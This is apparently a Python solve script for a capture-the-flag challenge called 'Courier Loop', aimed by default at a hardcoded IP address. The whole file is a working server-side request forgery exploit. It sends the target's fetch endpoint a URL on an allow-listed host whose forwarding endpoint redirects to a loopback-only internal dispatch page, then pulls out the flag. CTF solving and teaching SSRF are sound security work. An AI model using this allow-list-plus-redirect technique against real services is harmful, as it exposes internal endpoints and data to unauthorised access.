#!/usr/bin/env python3
"""
Courier Loop: SSRF through validated start-host plus followed redirect.
The courier allows pickups starting at noticeboard, then follows the noticeboard
forwarding endpoint to the loopback-only internal dispatch page.
"""
import re
import sys
import time
from urllib.parse import quote

import requests


BASE = sys.argv[1].rstrip("/") if len(sys.argv) > 1 else "http://134.209.109.33:5001"
FLAG_RE = re.compile(r"MCSC2026\{[^}]+\}")


def main() -> None:
    started = time.monotonic()
    internal_url = "http://127.0.0.1:5000/internal/dispatch"
    pickup_url = "http://noticeboard:5000/notice/forward?to=" + quote(internal_url, safe=":/")

    response = requests.post(BASE + "/fetch", data={"url": pickup_url}, timeout=15)
    response.raise_for_status()

    match = FLAG_RE.search(response.text)
    if not match:
        print(response.text)
        raise SystemExit("flag not found in courier response")

    print(match.group(0))
    print(f"runtime: {time.monotonic() - started:.1f}s")


if __name__ == "__main__":
    main()
